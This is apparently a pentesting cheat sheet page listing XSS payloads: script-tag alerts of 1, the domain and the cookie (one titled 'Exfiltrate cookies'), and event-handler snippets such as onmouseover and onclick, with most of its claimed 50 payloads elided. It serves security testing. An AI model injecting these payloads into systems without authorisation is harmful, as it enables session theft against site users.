---
description: >-
  Cross-Site Scripting (XSS) payloads for testing reflected, stored, and
  DOM-based XSS vulnerabilities. (50 payloads)....
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# XSS

## XSS Payloads & Filter Bypass — Cheat Sheet

<details open>

<summary>Basic Payloads</summary>

{% code title="Classic script injection" overflow="wrap" %}
```html
<script>alert(1)</script>
```
{% endcode %}

{% code title="Show current domain" overflow="wrap" %}
```html
<script>alert(document.domain)</script>
```
{% endcode %}

{% code title="Exfiltrate cookies" overflow="wrap" %}
```html
<script>alert(document.cookie)</script>
```
{% endcode %}

....

</details>



<details open>

<summary>Event handlers</summary>

{% code title="Mouse over event" overflow="wrap" %}
```html
<div onmouseover="alert(1)">hover me</div>
```
{% endcode %}

{% code title="Mouse enter event" overflow="wrap" %}
```html
<div onmouseenter="alert(1)">hover me</div>
```
{% endcode %}

{% code title="Click handler" overflow="wrap" %}
```html
<a href="#" onclick="alert(1)">click</a>
```
{% endcode %}

....

</details>

....
